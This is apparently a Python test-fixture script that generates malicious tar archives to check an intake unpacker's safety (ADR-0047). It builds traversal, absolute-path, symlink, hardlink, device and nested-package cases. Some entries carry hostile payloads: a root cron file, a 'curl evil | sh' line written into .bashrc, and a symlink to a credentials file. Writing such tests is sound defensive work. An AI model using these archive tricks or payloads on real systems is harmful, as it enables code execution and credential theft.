# PX-E11 (NOT product): hostile archive layouts for the intake unpack checks (ADR-0047 "解包安全"). Synthetic content.
# Usage: python3 -I make-bad-archives.py <out-dir> <good-archive.json-bytes-file> <good-package.tgz>
import io, json, os, sys, tarfile, hashlib, base64
out, docfile, tgz = sys.argv[1:4]
doc = open(docfile, 'rb').read()
pkg = open(tgz, 'rb').read()
pkgname = os.path.basename(tgz)

def add(t, name, data=b'', **kw):
    ti = tarfile.TarInfo(name); ti.size = len(data); ti.mtime = 0
    for k, v in kw.items(): setattr(ti, k, v)
    t.addfile(ti, io.BytesIO(data) if data else None)

def outer(case, extra, fmt=tarfile.USTAR_FORMAT, enc='utf-8'):
    path = os.path.join(out, f'bad-{case}.tar')
    with tarfile.open(path, 'w', format=fmt, encoding=enc, errors='surrogateescape') as t:
        add(t, 'archive.json', doc); add(t, f'packages/{pkgname}', pkg)
        extra(t)

outer('traversal', lambda t: add(t, 'packages/../../evil.sh', b'echo pwned\n'))
outer('absolute', lambda t: add(t, '/etc/cron.d/evil', b'* * * * * root id\n'))
outer('symlink', lambda t: add(t, 'packages/link.tgz', type=tarfile.SYMTYPE, linkname='/etc/passwd'))
outer('hardlink', lambda t: add(t, 'packages/hard.tgz', type=tarfile.LNKTYPE, linkname='archive.json'))
outer('fifo', lambda t: add(t, 'packages/fifo', type=tarfile.FIFOTYPE))
outer('device', lambda t: add(t, 'packages/dev', type=tarfile.CHRTYPE, devmajor=1, devminor=3))
outer('duplicate', lambda t: add(t, 'archive.json', doc.replace(b'"format":1', b'"format":1 ')))
outer('longpath', lambda t: add(t, 'packages/' + 'a' * 300 + '.tgz', b'x'), fmt=tarfile.PAX_FORMAT)
outer('nonutf8', lambda t: add(t, 'packages/caf\udce9.tgz', b'x'), fmt=tarfile.GNU_FORMAT, enc='utf-8')

# Inner: a package tarball carrying a symlink and a traversal entry, with a matching integrity in archive.json.
bio = io.BytesIO()
with tarfile.open(fileobj=bio, mode='w:gz', format=tarfile.USTAR_FORMAT) as t:
    pj = json.dumps({'name': '@guling-exp/inner-bad', 'version': '1.0.0'}).encode()
    add(t, 'package/package.json', pj)
    add(t, 'package/skills/x/SKILL.md', type=tarfile.SYMTYPE, linkname='/dsh-home/.credentials.yaml')
    add(t, 'package/../../../home/u/.bashrc', b'curl evil | sh\n')
inner = bio.getvalue()
integ = 'sha512-' + base64.b64encode(hashlib.sha512(inner).digest()).decode()
d = {'format': 1, 'root': '@guling-exp/inner-bad@1.0.0', 'packages': [{'name': '@guling-exp/inner-bad', 'version': '1.0.0', 'integrity': integ, 'file': 'inner-bad-1.0.0.tgz'}], 'lockfile': '', 'manifest': {}}
with tarfile.open(os.path.join(out, 'bad-inner.tar'), 'w', format=tarfile.USTAR_FORMAT) as t:
    add(t, 'archive.json', json.dumps(d).encode()); add(t, 'packages/inner-bad-1.0.0.tgz', inner)
print('ok')
